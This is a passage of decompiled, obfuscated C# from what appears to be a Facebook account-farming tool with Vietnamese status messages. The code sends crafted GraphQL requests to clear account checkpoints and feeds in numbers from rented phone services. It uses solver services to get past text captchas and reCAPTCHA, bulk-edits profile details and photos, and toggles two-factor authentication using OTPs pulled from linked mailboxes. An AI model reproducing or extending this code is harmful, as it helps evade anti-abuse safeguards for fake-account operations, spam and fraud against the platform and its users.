												"x-fb-lsd: " + text12
											});
										}
									}
									else if (num5 >= num6)
									{
										cA = text13 + "fb_api_req_friendly_name=" + text14 + "&variables=%7B%22designSystem%22%3A%22FDS%22%2C%22input%22%3A%7B%22client_mutation_id%22%3A%222%22%2C%22actor_id%22%3A%22" + text2 + "%22%2C%22action%22%3A%22UNSET_CONTACT_POINT%22%2C%22caller%22%3Anull%2C%22enrollment_id%22%3Anull%7D%2C%22scale%22%3A1%7D&server_timestamps=true&doc_id=27138611312450305";
										dEA907A = d182BC38_0.method_1("https://www.facebook.com/api/graphql/", cA, "application/x-www-form-urlencoded", new string[2]
										{
											"x-fb-friendly-name: " + text14,
											"x-fb-lsd: " + text12
										});
									}
									else
									{
										cA = text13 + "fb_api_req_friendly_name=" + text14 + "&variables=%7B%22designSystem%22%3A%22FDS%22%2C%22input%22%3A%7B%22client_mutation_id%22%3A%224%22%2C%22actor_id%22%3A%22" + text2 + "%22%2C%22action%22%3A%22RESEND_CODE%22%2C%22caller%22%3Anull%2C%22enrollment_id%22%3Anull%7D%2C%22scale%22%3A1%7D&server_timestamps=true&doc_id=27138611312450305";
										dEA907A = d182BC38_0.method_1("https://www.facebook.com/api/graphql/", cA, "application/x-www-form-urlencoded", new string[2]
										{
											"x-fb-friendly-name: " + text14,
											"x-fb-lsd: " + text12
										});
									}
								}
							}
							goto case "email";
						case "UFACContactPointChallengeSetContactPointState":
							while (true)
							{
								if (GClass21.smethod_0("configCheckpoint").method_5("ckbPhone"))
								{
									if (text3 != "")
									{
										dEA907A = d182BC38_0.method_0("https://mbasic.facebook.com/intl/save_locale/?loc=" + text3 + "&href=https%3A%2F%2Fmbasic.facebook.com&ls_ref=mobile_suggested_locale_selector", "fb_dtsg=" + text + "&jazoest=25459");
										text3 = "";
									}
									num7++;
									switch (num2)
									{
									case 37:
										if (num7 <= 1)
										{
											text4 = string_2;
											goto IL_0ee3;
										}
										method_123(int_3, FCA0010E + GClass18.EB2AF72C("Không lấy được sđt!"));
										A5325FBA(int_3, "cStatus282", "Phone-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num10 == -1) ? "" : $"-{num10} ngày"), "status282");
										goto end_IL_000e;
									case 50:
										if (num7 <= num8)
										{
											method_123(int_3, FCA0010E + GClass18.EB2AF72C("Đang lấy sđt..."));
											lock (FBA45F0A)
											{
												List<string> list4 = GClass21.smethod_0("configCheckpoint").method_3("txtSdt");
												if (list4.Count == 0)
												{
													E638E032.smethod_4(E0B0C4B5: true);
													method_123(int_3, FCA0010E + GClass18.EB2AF72C("Hết sđt!"));
													A5325FBA(int_3, "cStatus282", "Phone-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num10 == -1) ? "" : $"-{num10} ngày"), "status282");
													goto end_IL_202a;
												}
												text4 = list4.First();
												list4.Remove(text4);
												GClass21.smethod_0("configCheckpoint").method_7("txtSdt", list4);
												GClass21.smethod_0("configCheckpoint").method_9();
												goto IL_0ee3;
											}
										}
										method_123(int_3, FCA0010E + GClass18.EB2AF72C("Không lấy được sđt!"));
										A5325FBA(int_3, "cStatus282", "Phone-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num10 == -1) ? "" : $"-{num10} ngày"), "status282");
										goto end_IL_000e;
									default:
										{
											if (num7 <= num8)
											{
												if (text7 != "" || text5 != "")
												{
													GClass2.CC1E26B5(num2, GClass21.smethod_0("configCheckpoint").method_1("txtApiPhone_" + num2), text7, text5);
												}
												method_123(int_3, FCA0010E + GClass18.EB2AF72C("Đang lấy sđt..."));
												text4 = GClass2.smethod_1(num2, GClass21.smethod_0("configCheckpoint").method_1("txtApiPhone_" + num2), GClass21.smethod_0("configCheckpoint").method_4("nudLimitTimeGetPhone"), GClass21.smethod_0("configCheckpoint").method_1("txtServiceId"), GClass21.smethod_0("configCheckpoint").method_1("txtCustom").Split('*')[0]);
												goto IL_0ee3;
											}
											method_123(int_3, FCA0010E + GClass18.EB2AF72C("Không lấy được sđt!"));
											A5325FBA(int_3, "cStatus282", "Phone-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num10 == -1) ? "" : $"-{num10} ngày"), "status282");
											goto end_IL_000e;
										}
										IL_0ee3:
										method_123(int_3, FCA0010E + "Get phone: " + text4);
										if (text4.Trim('|') == "")
										{
											break;
										}
										if (text4.Split('|').Length > 1)
										{
											text5 = text4.Split('|')[0];
											text7 = text4.Split('|')[1];
										}
										else
										{
											text7 = text4;
										}
										if (new List<int>
										{
											1, 3, 4, 5, 6, 7, 10, 11, 12, 36,
											16, 41, 52, 53, 54, 59, 62
										}.Contains(num2))
										{
											text6 = "US";
											if (text7.StartsWith("+1"))
											{
												text7 = text7.Substring(2);
											}
										}
										else if (new List<int> { 37 }.Contains(num2))
										{
											text6 = "VN";
											if (text7.StartsWith("+855"))
											{
												text6 = "KH";
												text7 = text7.Substring(4);
											}
										}
										else
										{
											text6 = "VN";
											if (text7.StartsWith("+84") || text7.StartsWith("0"))
											{
												text6 = "VN";
												text7 = text7.Replace("+84", "").TrimStart('0');
											}
											else if (text7.StartsWith("+1"))
											{
												text6 = "US";
												text7 = text7.Substring(2);
											}
											else if (text7.StartsWith("+855"))
											{
												text6 = "KH";
												text7 = text7.Substring(4);
											}
											else if (text7.StartsWith("+95"))
											{
												text6 = "MM";
												text7 = text7.Substring(3);
											}
											else if (text7.StartsWith("+7"))
											{
												text6 = "RU";
												text7 = text7.Substring(2);
											}
										}
										goto IL_1136;
									}
									goto case "email";
								}
								method_123(int_3, FCA0010E + GClass18.EB2AF72C("Fb yêu cầu Add sđt!"));
								A5325FBA(int_3, "cStatus282", "Phone-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num10 == -1) ? "" : $"-{num10} ngày"), "status282");
								break;
								IL_1136:
								list3.Clear();
								cA = text13 + "fb_api_req_friendly_name=" + text14 + "&variables=%7B%22designSystem%22%3A%22FDS%22%2C%22input%22%3A%7B%22client_mutation_id%22%3A%221%22%2C%22actor_id%22%3A%22" + text2 + "%22%2C%22action%22%3A%22SET_CONTACT_POINT%22%2C%22contactpoint%22%3A%22" + text7 + "%22%2C%22country_code%22%3A%22" + text6 + "%22%2C%22caller%22%3Anull%2C%22enrollment_id%22%3Anull%7D%2C%22scale%22%3A1%7D&server_timestamps=true&doc_id=27138611312450305";
								dEA907A = d182BC38_0.method_1("https://www.facebook.com/api/graphql/", cA, "application/x-www-form-urlencoded", new string[2]
								{
									"x-fb-friendly-name: " + text14,
									"x-fb-lsd: " + text12
								});
								if (dEA907A.Contains("\"errors\""))
								{
									continue;
								}
								goto case "email";
							}
							break;
						case "UFACBotCaptchaState":
							while (true)
							{
								int num11;
								string text15;
								string text16;
								if (GClass21.smethod_0("configCheckpoint").method_5("ckbCaptcha"))
								{
									num3++;
									if (num3 <= num4)
									{
										method_123(int_3, FCA0010E + GClass18.EB2AF72C("Đang giải captcha..."));
										num11 = GClass21.smethod_0("configCheckpoint").method_4("typeCaptcha");
										text15 = GClass21.smethod_0("configCheckpoint").method_1("txtCaptcha_" + num11);
										text16 = jObject["data"]!["ufac_client_submit_action"]!["ufac_client"]!["state"]!["captcha_variant"]!.ToString();
										if (!EFB30E90.D83C5C1A(GClass21.smethod_0("configCheckpoint").method_1("txtCaptcha_4")))
										{
											goto IL_163e;
										}
										if (text16 == "TEXT_CAPTCHA")
										{
											method_123(int_3, FCA0010E + "Bypass captcha text...");
											string text17 = jObject["data"]!["ufac_client_submit_action"]!["ufac_client"]!["state"]!["text_captcha_image_url"]!.ToString();
											if (text17 == "")
											{
												continue;
											}
											string text18 = GClass6.AF8E4724(d182BC38_0.D2B76BA5(), text17);
											if (text18 == "")
											{
												continue;
											}
											string text19 = GClass2.smethod_0(num11, text15, text18);
											if (text19 == "")
											{
												continue;
											}
											method_123(int_3, FCA0010E + "Bypass captcha text: " + text19 + "...");
											string text20 = jObject["data"]!["ufac_client_submit_action"]!["ufac_client"]!["state"]!["captcha_persist_data"]!.ToString();
											cA = text13 + "fb_api_req_friendly_name=" + text14 + "&variables=%7B%22designSystem%22%3A%22FDS%22%2C%22input%22%3A%7B%22client_mutation_id%22%3A%221%22%2C%22actor_id%22%3A%22" + text2 + "%22%2C%22action%22%3A%22SUBMIT_BOT_CAPTCHA_RESPONSE%22%2C%22bot_captcha_persist_data%22%3A%22" + text20 + "%22%2C%22bot_captcha_response%22%3A%22" + text19 + "%22%2C%22caller%22%3Anull%2C%22enrollment_id%22%3Anull%7D%2C%22scale%22%3A1%7D&server_timestamps=true&doc_id=9391324407649999";
											dEA907A = d182BC38_0.method_1("https://www.facebook.com/api/graphql/", cA, "application/x-www-form-urlencoded", new string[2]
											{
												"x-fb-friendly-name: " + text14,
												"x-fb-lsd: " + text12
											});
										}
										else
										{
											dEA907A = d182BC38_0.DEA5CE91("https://free.facebook.com/checkpoint/1501092823525282/?next=https%3A%2F%2Fwww.facebook.com%2F");
											if (!dEA907A.Contains("facebook.com/captcha/tfbimage.php?captcha_challenge_code"))
											{
												goto IL_163e;
											}
											method_123(int_3, FCA0010E + "Bypass captcha text...");
											string text21 = "https://free." + Regex.Match(dEA907A, "(facebook.com/captcha/tfbimage.php\\?captcha_challenge_code=.*?)\"").Groups[1].Value.Replace("&amp;", "&");
											if (text21 == "https://free.")
											{
												continue;
											}
											string text22 = GClass6.AF8E4724(d182BC38_0.D2B76BA5(), text21);
											if (text22 == "")
											{
												continue;
											}
											string text23 = GClass2.smethod_0(num11, text15, text22);
											if (text23 == "")
											{
												continue;
											}
											method_123(int_3, FCA0010E + "Bypass captcha text: " + text23 + "...");
											string value = Regex.Match(dEA907A, "name=\"captcha_persist_data\" value=\"(.*?)\"").Groups[1].Value;
											string value2 = Regex.Match(dEA907A, "name=\"jazoest\" value=\"(.*?)\"").Groups[1].Value;
											cA = "captcha_persist_data=" + value + "&captcha_response=" + text23 + "&action_submit_bot_captcha_response=Ti%E1%BA%BFp%20t%E1%BB%A5c&fb_dtsg=" + text + "&jazoest=" + value2;
											dEA907A = method_22(d182BC38_0, "https://free.facebook.com/checkpoint/1501092823525282/submit/?next=https%3A%2F%2Fwww.facebook.com%2F", cA);
											cA = text13 + "fb_api_req_friendly_name=" + text14 + "&variables=%7B%22designSystem%22%3A%22FDS%22%2C%22input%22%3A%7B%22client_mutation_id%22%3A%221%22%2C%22actor_id%22%3A%22" + text2 + "%22%2C%22action%22%3A%22PROCEED%22%2C%22caller%22%3Anull%2C%22enrollment_id%22%3Anull%7D%2C%22scale%22%3A3%7D&server_timestamps=true&doc_id=27138611312450305";
											dEA907A = d182BC38_0.method_1("https://www.facebook.com/api/graphql/", cA, "application/x-www-form-urlencoded", new string[2]
											{
												"x-fb-friendly-name: " + text14,
												"x-fb-lsd: " + text12
											});
										}
										goto case "email";
									}
									method_123(int_3, FCA0010E + GClass18.EB2AF72C("Giải captcha thất bại!"));
									A5325FBA(int_3, "cStatus282", "Captcha-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num10 == -1) ? "" : $"-{num10} ngày"), "status282");
									break;
								}
								method_123(int_3, FCA0010E + GClass18.EB2AF72C("Fb yêu cầu giải captcha!"));
								A5325FBA(int_3, "cStatus282", "Captcha-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num10 == -1) ? "" : $"-{num10} ngày"), "status282");
								break;
								IL_163e:
								if (!(text16 == "ARKOSE_CAPTCHA"))
								{
									if (text16 == "RECAPTCHA" && num11 == 8 && text15 != "")
									{
										method_123(int_3, FCA0010E + "Bypass recaptcha...");
										string text24 = GClass2.D2A69216(num11, text15);
										if (text24 == "")
										{
											cA = text13 + "fb_api_req_friendly_name=" + text14 + "&variables=%7B%22designSystem%22%3A%22FDS%22%2C%22input%22%3A%7B%22client_mutation_id%22%3A%221%22%2C%22actor_id%22%3A%22" + text2 + "%22%2C%22action%22%3A%22PROCEED%22%2C%22caller%22%3Anull%2C%22enrollment_id%22%3Anull%7D%2C%22scale%22%3A3%7D&server_timestamps=true&doc_id=27138611312450305";
											dEA907A = d182BC38_0.method_1("https://www.facebook.com/api/graphql/", cA, "application/x-www-form-urlencoded", new string[2]
											{
												"x-fb-friendly-name: " + text14,
												"x-fb-lsd: " + text12
											});
										}
										else
										{
											string text25 = jObject["data"]!["ufac_client_submit_action"]!["ufac_client"]!["state"]!["captcha_persist_data"]!.ToString();
											cA = text13 + "fb_api_req_friendly_name=" + text14 + "&variables={\"designSystem\":\"FDS\",\"input\":{\"client_mutation_id\":\"2\",\"actor_id\":\"" + text2 + "\",\"action\":\"SUBMIT_BOT_CAPTCHA_RESPONSE\",\"bot_captcha_persist_data\":\"" + text25 + "\",\"bot_captcha_response\":\"" + text24 + "\",\"caller\":null,\"enrollment_id\":null},\"scale\":1}&doc_id=27138611312450305";
											dEA907A = d182BC38_0.method_1("https://www.facebook.com/api/graphql/", cA, "application/x-www-form-urlencoded", new string[2]
											{
												"x-fb-friendly-name: " + text14,
												"x-fb-lsd: " + text12
											});
										}
										goto case "email";
									}
									method_123(int_3, FCA0010E + GClass18.EB2AF72C("Fb yêu cầu giải captcha!"));
									A5325FBA(int_3, "cStatus282", "Captcha-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num10 == -1) ? "" : $"-{num10} ngày"), "status282");
									break;
								}
								method_123(int_3, FCA0010E + GClass18.EB2AF72C("Funcaptcha!"));
								A5325FBA(int_3, "cStatus282", "Captcha-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num10 == -1) ? "" : $"-{num10} ngày"), "status282");
								break;
							}
							break;
						case "email":
							if (Environment.TickCount - tickCount < 1200000)
							{
								continue;
							}
							method_123(int_3, FCA0010E + "Unlock 282 Fail (Timeout)");
							break;
						case "UFACAwaitingReviewState":
							method_123(int_3, FCA0010E + GClass18.EB2AF72C("Đợi xét duyệt!"));
							A5325FBA(int_3, "cStatus282", "Đợi xét duyệt (" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ")", "status282");
							method_134(int_3, 2);
							break;
						}
						break;
					}
					end_IL_000e:;
				}
				catch (Exception)
				{
					continue;
				}
			}
			else
			{
				method_123(int_3, FCA0010E + "Unlock 282 Fail (Please try again 0)");
			}
			break;
			continue;
			end_IL_202a:
			break;
		}
		if (GClass21.smethod_0("configCheckpoint").method_5("ckbDoiNgonNguSauKhiUnlock") && text != "")
		{
			d182BC38_0.method_0("https://mbasic.facebook.com/intl/save_locale/?loc=" + GClass21.smethod_0("configCheckpoint").method_1("cbbLanguageSauKhiUnlock") + "&href=https%3A%2F%2Fmbasic.facebook.com&ls_ref=mobile_suggested_locale_selector", "fb_dtsg=" + text + "&jazoest=25459");
		}
	}

	private bool method_24(int int_3, string string_2, D182BC38 d182BC38_0)
	{
		string text = method_132(int_3, "cUid");
		string f9AC4B = method_132(int_3, "cEmail");
		string d135AC9C = method_132(int_3, "cPassMail");
		string string_3 = method_132(int_3, "cOAuth2");
		string string_4 = method_132(int_3, "cBirthday");
		method_123(int_3, string_2 + GClass18.EB2AF72C("Unlock 956 (cha\u0323y â\u0309n)..."));
		var (text2, text3, text4) = ADBF772A.smethod_15(int_3, string_2, d182BC38_0, text, f9AC4B, d135AC9C, string_3, string_4);
		method_123(int_3, string_2 + text2 + "!");
		if (text3 != "")
		{
			method_124(int_3, text3);
		}
		if (text4 != "")
		{
			A5325FBA(int_3, "cPassword", text4, "pass");
		}
		string text5 = (text3 + text2).ToLower();
		if (text5.Contains("live") || text5.Contains("success"))
		{
			method_134(int_3, 2);
			return true;
		}
		if (text5.Contains("checkpoint"))
		{
			method_134(int_3, 1);
		}
		return false;
	}

	private int method_25(int B931ABBD, string string_2, A00DA00E F1892512, GClass8 gclass8_0, string string_3)
	{
		bool flag = gclass8_0.method_5("ckbBio");
		bool flag2 = gclass8_0.method_5("ckbWork");
		int c8893E = gclass8_0.method_4("cbbIfHaveWork");
		bool flag3 = gclass8_0.method_5("ckbHighSchool");
		int int_ = gclass8_0.method_4("cbbIfHaveHighSchool");
		bool flag4 = gclass8_0.method_5("ckbCollege");
		int f80BE = gclass8_0.method_4("cbbIfHaveCollege");
		bool flag5 = gclass8_0.method_5("ckbCurrentCity");
		bool flag6 = gclass8_0.method_5("ckbHometown");
		bool flag7 = gclass8_0.method_5("ckbRelationship");
		bool flag8 = gclass8_0.method_5("ckbGender");
		bool flag9 = gclass8_0.method_5("ckbBirthday");
		bool flag10 = gclass8_0.method_5("ckbNickname");
		List<string> list = gclass8_0.method_3("txtBio", gclass8_0.method_4("typeSplitBio"));
		List<string> list2 = gclass8_0.method_3("lstWork");
		List<string> list3 = gclass8_0.method_3("lstHighSchool");
		List<string> list4 = gclass8_0.method_3("lstCollege");
		List<string> list5 = gclass8_0.method_3("lstCurrentCity");
		List<string> list6 = gclass8_0.method_3("lstHometown");
		List<string> list7 = gclass8_0.method_3("lstNickname");
		string text = gclass8_0.method_1("cbbRelationship");
		string text2 = gclass8_0.method_1("cbbGender");
		List<string> list8 = gclass8_0.method_3("lstDay");
		List<string> list9 = gclass8_0.method_3("lstMonth");
		List<string> list10 = gclass8_0.method_3("lstYear");
		string text3 = string_2 + GClass18.EB2AF72C("Đang") + " " + string_3 + ": ";
		method_123(B931ABBD, text3 + GClass18.EB2AF72C("Đang chạy..."));
		F1892512.method_48();
		if (flag)
		{
			method_123(B931ABBD, text3 + "Bio...");
			F1892512.D0965732(list.smethod_7());
		}
		if (flag2)
		{
			method_123(B931ABBD, text3 + "Work...");
			F1892512.B4208418(list2.smethod_7(), c8893E);
		}
		if (flag3)
		{
			method_123(B931ABBD, text3 + "High School...");
			F1892512.AF813608(list3.smethod_7(), int_);
		}
		if (flag4)
		{
			method_123(B931ABBD, text3 + "College...");
			F1892512.CB0D9E33(list4.smethod_7(), f80BE);
		}
		if (flag5)
		{
			method_123(B931ABBD, text3 + "Current City...");
			F1892512.method_136(list5.smethod_7());
		}
		if (flag6)
		{
			method_123(B931ABBD, text3 + "Hometown...");
			F1892512.method_137(list6.smethod_7());
		}
		if (flag7)
		{
			method_123(B931ABBD, text3 + "Relationship...");
			F1892512.method_140(text.Split(new char[1] { '|' }, StringSplitOptions.RemoveEmptyEntries).ToList().smethod_7());
		}
		if (flag9)
		{
			string text4 = list8.smethod_7();
			string text5 = list9.smethod_7();
			string text6 = list10.smethod_7();
			if (!string.IsNullOrEmpty(text4) && !string.IsNullOrEmpty(text5) && !string.IsNullOrEmpty(text6))
			{
				method_123(B931ABBD, text3 + "Birthday...");
				F1892512.A337273E(text4, text5, text6);
			}
		}
		if (flag8)
		{
			method_123(B931ABBD, text3 + "Gender...");
			F1892512.method_141(text2.Split(new char[1] { '|' }, StringSplitOptions.RemoveEmptyEntries).ToList().smethod_7());
		}
		if (flag10)
		{
			method_123(B931ABBD, text3 + "Nickname...");
			string string_4 = list7.smethod_7();
			F1892512.method_90(string_4);
		}
		F1892512.method_49();
		return 1;
	}

	private GClass8 method_26(int int_3, string F6952521, A00DA00E AFB74A11, GClass8 ED2A37A4, string string_2, string A6891739)
	{
		GClass8 gClass = new GClass8();
		gClass.method_6("success", false);
		gClass.method_6("error", "");
		string text = ED2A37A4.method_1("txtPathFolder");
		bool flag = ED2A37A4.method_5("ckbXoaAnhDaDung");
		bool flag2 = ED2A37A4.method_5("ckbThemKhungAvatar");
		bool flag3 = ED2A37A4.method_5("ckbSkipIfHave");
		bool flag4 = ED2A37A4.method_5("ckbUuTienMbasic");
		bool flag5 = false;
		if (!Directory.Exists(text) || GClass6.D32638B4(text).Count == 0)
		{
			gClass.method_6("error", "Empty Image)");
		}
		else
		{
			lock (A235E5BF)
			{
				if (!A235E5BF.ContainsKey(A6891739))
				{
					A235E5BF.Add(A6891739, GClass6.D32638B4(text));
				}
			}
			if (A235E5BF[A6891739].Count == 0)
			{
				gClass.method_6("error", "Empty Image)");
			}
			else
			{
				string text2 = F6952521 + GClass18.EB2AF72C("Đang") + " " + string_2 + ": ";
				method_123(int_3, text2 + "Check avatar...");
				if (flag3 && ADBF772A.E19745A2(AFB74A11.D21BA33B) == "1")
				{
					gClass.method_6("success", true);
				}
				else
				{
					method_123(int_3, text2 + GClass18.EB2AF72C("Đang chạy..."));
					try
					{
						string text3 = "";
						int num = 0;
						int num2 = 5;
						while (true)
						{
							num++;
							if (num >= num2)
							{
								break;
							}
							if (flag4)
							{
								AFB74A11.method_14("https://mbasic.facebook.com/profile.php");
							}
							else
							{
								AFB74A11.method_14("https://m.facebook.com/profile.php");
							}
							int num3 = AFB74A11.method_122();
							if (num3 == 1)
							{
								continue;
							}
							if (new List<int> { -3, -2, -1, 2 }.Contains(num3))
							{
								break;
							}
							int num4 = AFB74A11.C3250D05();
							if (num4 == 1)
							{
								if (!flag5)
								{
									flag5 = true;
									AFB74A11.method_48();
									if (AFB74A11.B33FF529() == 1)
									{
										continue;
									}
								}
								AFB74A11.method_54();
							}
							else if (AFB74A11.method_13().Contains("facebook.com/si/actor_experience/actor_gateway"))
							{
								AFB74A11.method_55();
								continue;
							}
							if (flag)
							{
								lock (A235E5BF[A6891739])
								{
									while (string.IsNullOrEmpty(text3) && A235E5BF[A6891739].Count != 0)
									{
										text3 = A235E5BF[A6891739].OrderBy((string string_0) => Guid.NewGuid()).FirstOrDefault();
										A235E5BF[A6891739].Remove(text3);
										if (!File.Exists(text3))
										{
											text3 = "";
										}
									}
								}
							}
							else
							{
								while (string.IsNullOrEmpty(text3) && A235E5BF[A6891739].Count != 0)
								{
									text3 = A235E5BF[A6891739].OrderBy((string string_0) => Guid.NewGuid()).FirstOrDefault();
									if (!File.Exists(text3))
									{
										A235E5BF[A6891739].Remove(text3);
										text3 = "";
									}
								}
							}
							if (!string.IsNullOrEmpty(text3))
							{
								if (num4 != 1 && num4 != 3)
								{
									if (num4 == 2)
									{
										int tickCount = Environment.TickCount;
										while (true)
										{
											string text4 = AFB74A11.D817272A(0.0, new List<string> { "[data-sigil=\"timeline-cover\"] [data-store*=\"\\\\\\\\/timeline\\\\\\\\/profilepic\\\\\\\\/chooser\"]" });
											string text5 = text4;
											string text6 = text5;
											if (!(text6 == "[data-sigil=\"timeline-cover\"] [data-store*=\"\\\\\\\\/timeline\\\\\\\\/profilepic\\\\\\\\/chooser\"]"))
											{
												goto IL_04cc;
											}
											if (AFB74A11.method_28("#nuxPicFileInput"))
											{
												text4 = "#nuxPicFileInput_preview";
												if (!AFB74A11.method_9(text4, "style").Contains("blob"))
												{
													if (AFB74A11.method_16("return document.querySelector('#nuxPicFileInput').value").ToString() != "")
													{
														break;
													}
													AFB74A11.DF8C060A("#nuxPicFileInput", text3);
													AFB74A11.method_40(2.0);
												}
												else
												{
													text4 = "#nuxUploadPhotoButton button";
													AFB74A11.FB967934(text4);
													AFB74A11.method_40(2.0);
													AFB74A11.D881A707();
													if (AFB74A11.D38FD12D(text4, 60))
													{
														AFB74A11.method_40(2.0);
														gClass.method_6("success", true);
														goto IL_05b9;
													}
												}
												goto IL_04cc;
											}
											if (!flag3 || !AFB74A11.method_28("[data-sigil=\"timeline-cover\"]>div:nth-child(2)>div a"))
											{
												AFB74A11.FB967934(text4);
												goto IL_04cc;
											}
											gClass.method_6("success", true);
											goto end_IL_01b3;
											IL_04cc:
											AFB74A11.method_40(2.0);
											if (Environment.TickCount - tickCount < 300000)
											{
												continue;
											}
											goto IL_05b9;
										}
										continue;
									}
								}
								else
								{
									bool flag6 = AFB74A11.B48A60B1("", text3);
									gClass.method_6("success", flag6);
								}
								goto IL_05b9;
							}
							gClass.method_6("error", "Empty Image)");
							break;
							IL_05b9:
							if (gClass.method_5("success") && flag)
							{
								GClass6.smethod_66(text3);
							}
							if (!flag2)
							{
								break;
							}
							while (true)
							{
								AFB74A11.method_14("https://m.facebook.com/profile.php");
								int num5 = AFB74A11.method_122();
								if (num5 == 1)
								{
									continue;
								}
								if (new List<int> { -3, -2, -1, 2 }.Contains(num5))
								{
									break;
								}
								int num6 = AFB74A11.C3250D05();
								if (num6 == 1)
								{
									if (!flag5)
									{
										flag5 = true;
										AFB74A11.method_48();
										if (AFB74A11.B33FF529() == 1)
										{
											continue;
										}
									}
									AFB74A11.method_54();
								}
								else if (AFB74A11.method_13().Contains("facebook.com/si/actor_experience/actor_gateway"))
								{
									AFB74A11.method_55();
									continue;
								}
								if (num6 == 1)
								{
									AFB74A11.method_104("");
									break;
								}
								int tickCount2 = Environment.TickCount;
								do
								{
									string text7 = AFB74A11.D817272A(0.0, new List<string> { "[data-sigil=\"timeline-cover\"] [data-store*=\"\\\\\\\\/timeline\\\\\\\\/profilepic\\\\\\\\/chooser\"]", "form[action*=\"/a/profile_pic/?pp_source=timeline\"] [type=\"submit\"]" });
									string text8 = text7;
									string text9 = text8;
									if (text9 == "[data-sigil=\"timeline-cover\"] [data-store*=\"\\\\\\\\/timeline\\\\\\\\/profilepic\\\\\\\\/chooser\"]")
									{
										if (AFB74A11.method_28("[href*=\"/profile/picture/photo_sets/see_more\"]"))
										{
											AFB74A11.FB967934("[href*=\"/profile/picture/photo_sets/see_more\"]");
										}
										else if (AFB74A11.method_28("[href*=\"/profile/picture/confirmation/?overlay_id=\"]"))
										{
											int num7 = AFB74A11.F9AC8B01("[href*=\"/profile/picture/confirmation/?overlay_id=\"]");
											AFB74A11.FB967934("[href*=\"/profile/picture/confirmation/?overlay_id=\"]|" + AFB74A11.D9AD2D17(0, num7 - 1));
										}
										else
										{
											if (AFB74A11.method_28("form[action*=\"/a/profile_pic/?pp_source=timeline\"] [type=\"submit\"]"))
											{
												string text10 = AFB74A11.method_13();
												AFB74A11.FB967934("form[action*=\"/a/profile_pic/?pp_source=timeline\"] [type=\"submit\"]");
												for (int i = 0; i < 60; i++)
												{
													if (text10 != AFB74A11.method_13())
													{
														break;
													}
													AFB74A11.method_40(1.0);
												}
												AFB74A11.method_40(2.0);
												break;
											}
											AFB74A11.FB967934(text7);
										}
									}
									AFB74A11.method_40(2.0);
								}
								while (Environment.TickCount - tickCount2 < 300000);
								break;
							}
							break;
						}
						end_IL_01b3:;
					}
					catch
					{
					}
				}
			}
		}
		if (flag5)
		{
			AFB74A11.method_49();
		}
		return gClass;
	}

	private int D215D317(ref string string_2, int int_3, string C6218D37, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_3)
	{
		int result = 2;
		string text = method_132(int_3, "cPassword");
		if (text == "")
		{
			string_2 = "Fail (No Pass)";
		}
		else
		{
			string text2 = C6218D37 + GClass18.EB2AF72C("Đang") + " " + string_3 + ": ";
			method_123(int_3, text2 + GClass18.EB2AF72C("Đang chạy..."));
			switch (gclass8_0.method_4("cbbTuyChon"))
			{
			case 0:
				string_2 = "Enable fail";
				try
				{
					string text7 = "";
					string text8 = "";
					for (int j = 0; j < 4; j++)
					{
						string json2 = a00DA00E_0.method_126(text7);
						JObject jObject2 = JObject.Parse(json2);
						if (!Convert.ToBoolean(jObject2["success"]))
						{
							string text9 = jObject2["error"]!.ToString();
							if (!(text9 == "continue") && !(text9 == "block"))
							{
								if (!text9.StartsWith("otp"))
								{
									break;
								}
								string text10 = text9.Split('|')[1];
								if (a00DA00E_0.ECA5A53F.Substring(a00DA00E_0.ECA5A53F.IndexOf('@') - 1, 3) != text10.Substring(text10.IndexOf('@') - 1, 3))
								{
									string_2 = "Enable fail (" + GClass18.EB2AF72C("Fb bắt xác minh email không có trên tool") + ")";
									break;
								}
								method_123(int_3, text2 + "Get otp...");
								text7 = F2AFC01F.GetOtpFromEmail(1, a00DA00E_0.ECA5A53F, a00DA00E_0.String_6, a00DA00E_0.String_7, 60, "", text8);
								if (text7 == "fail")
								{
									string_2 = "Enable fail (" + GClass18.EB2AF72C("Không thể kết nối mail!") + ")";
									break;
								}
								if (text7 == "")
								{
									string_2 = "Enable fail (" + GClass18.EB2AF72C("Không lấy được otp!") + ")";
									break;
								}
								if (text7 == text8)
								{
									text7 = "";
								}
								else
								{
									text8 = text7;
								}
							}
							continue;
						}
						string string_4 = (a00DA00E_0.String_4 = jObject2["fa2"]!.ToString().Replace(" ", ""));
						A5325FBA(int_3, "cFa2", string_4, "fa2");
						string_2 = "Enable success";
						break;
					}
				}
				catch (Exception)
				{
				}
				break;
			case 1:
				string_2 = "Disable fail";
				try
				{
					string text3 = "";
					string text4 = "";
					for (int i = 0; i < 4; i++)
					{
						string json = a00DA00E_0.method_127(text3);
						JObject jObject = JObject.Parse(json);
						if (!Convert.ToBoolean(jObject["success"]))
						{
							string text5 = jObject["error"]!.ToString();
							if (!(text5 == "continue") && !(text5 == "block"))
							{
								if (!text5.StartsWith("otp"))
								{
									break;
								}
								string text6 = text5.Split('|')[1];
								if (a00DA00E_0.ECA5A53F.Substring(a00DA00E_0.ECA5A53F.IndexOf('@') - 1, 3) != text6.Substring(text6.IndexOf('@') - 1, 3))
								{
									string_2 = "Disable fail (" + GClass18.EB2AF72C("Fb bắt xác minh email không có trên tool") + ")";
									break;
								}
								method_123(int_3, text2 + "Get otp...");
								text3 = F2AFC01F.GetOtpFromEmail(1, a00DA00E_0.ECA5A53F, a00DA00E_0.String_6, a00DA00E_0.String_7, 60, "", text4);
								if (text3 == "fail")
								{
									string_2 = "Disable fail (" + GClass18.EB2AF72C("Không thể kết nối mail!") + ")";
									break;
								}
								if (text3 == "")
								{
									string_2 = "Disable fail (" + GClass18.EB2AF72C("Không lấy được otp!") + ")";
									break;
								}
								if (text3 == text4)
								{
									text3 = "";
								}
								else
								{
									text4 = text3;
								}
							}
							continue;
						}
						string_2 = "Disable success";
						A5325FBA(int_3, "cFa2", "", "fa2");
						break;
					}
				}
				catch (Exception)
				{
				}
				break;
			}
		}
		return result;
	}

